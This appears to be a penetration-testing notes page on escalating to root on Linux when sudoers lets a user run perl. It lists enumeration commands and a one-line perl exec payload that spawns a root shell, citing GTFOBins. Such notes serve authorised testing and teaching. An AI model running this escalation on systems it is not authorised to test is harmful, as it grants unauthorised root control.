---
title: "Sudo Perl Abuse | Linux Privilege Escalation"
description: >-
  Sudo (Perl) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo perl

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (Perl)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
When analyzing rights **sudoers**, it is noted that the user has permission to execute `perl` as **root**. This can be checked with the following command:

```bash
sudo -l 
```

<figure><img src="../../.gitbook/assets/{C9C8788B-FA82-4310-8975-BB72BD892772}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation

To use this configuration and get a shell with root privileges, just inject the following command:

{% embed url="https://gtfobins.github.io/gtfobins/perl/#sudo" %}

```bash
sudo /usr/bin/perl -e 'exec "/bin/sh";'
```

<figure><img src="../../.gitbook/assets/image (928).png" alt="" width="563"><figcaption></figcaption></figure>
